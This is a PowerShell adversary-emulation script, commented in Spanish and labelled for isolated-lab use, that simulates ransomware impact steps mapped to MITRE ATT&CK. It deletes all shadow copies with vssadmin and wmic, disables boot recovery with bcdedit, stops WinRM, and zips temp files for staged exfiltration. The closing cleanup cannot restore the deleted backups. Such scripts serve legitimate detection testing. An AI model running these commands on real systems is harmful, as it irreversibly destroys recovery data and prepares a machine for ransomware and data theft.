# ============================================================================
#  USO AUTORIZADO Y EDUCATIVO ÚNICAMENTE — laboratorio aislado.
#  Técnicas de impacto en Windows (simulación de ransomware + exfiltración).
#  MITRE: T1490, T1489, T1560.001
# ============================================================================
$ErrorActionPreference = "Continue"

Write-Output "== T1490: borrado de copias de sombra"
vssadmin delete shadows /all /quiet 2>$null
# variante WMI
wmic shadowcopy delete 2>$null
Start-Sleep 2

Write-Output "== T1490: desactivar recuperación de arranque"
bcdedit /set {default} recoveryenabled no 2>$null
Start-Sleep 2

Write-Output "== T1489: parada de servicio (WinRM como ejemplo no crítico)"
net stop WinRM 2>$null
Start-Sleep 2

Write-Output "== T1560.001: compresión de datos para exfiltración"
Compress-Archive -Path C:\Windows\Temp\*.txt -DestinationPath C:\Windows\Temp\exfil.zip -Force 2>$null
Start-Sleep 2

Write-Output "== LIMPIEZA =="
bcdedit /set {default} recoveryenabled yes 2>$null
net start WinRM 2>$null
Remove-Item C:\Windows\Temp\exfil.zip -Force 2>$null

Write-Output "FIN-IMPACT"
